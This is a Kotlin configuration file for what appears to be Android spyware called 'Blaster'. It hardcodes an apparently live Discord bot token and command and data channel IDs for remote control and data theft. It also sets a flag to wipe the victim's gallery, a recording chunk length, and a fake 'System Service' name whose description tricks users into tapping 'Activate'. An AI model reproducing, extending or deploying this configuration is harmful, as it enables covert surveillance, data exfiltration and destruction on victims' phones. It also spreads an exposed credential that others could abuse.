package com.blaster.app

object BlasterConfig {
    const val BOT_TOKEN          = "MTU3ODIzMzI2ODQyNjI1MjMwOA.GwD6W5.PNo0t3qBGjHz7sG9pRvii7WAVUo4Gl2bzyAy40"
    const val CMD_CHANNEL        = "1579465420639965258"
    const val DATA_CHANNEL       = "1579655798303236116"

    const val POLL_INTERVAL_MS   = 3000L
    const val WIPE_GALLERY       = true
    const val MAX_FILE_MB        = 8
    const val CHUNK_DURATION_SEC = 15
    const val FAKE_APP_NAME      = "System Service"
    const val FAKE_APP_DESC      = "Required system component. Tap Activate to continue."
    const val NOTIFICATION_CHANNEL = "blaster_fg"
    const val NOTIFICATION_ID    = 1337
    const val RETRY_INTERVAL_MS  = 5000L
    const val MAX_RETRIES        = 10
}
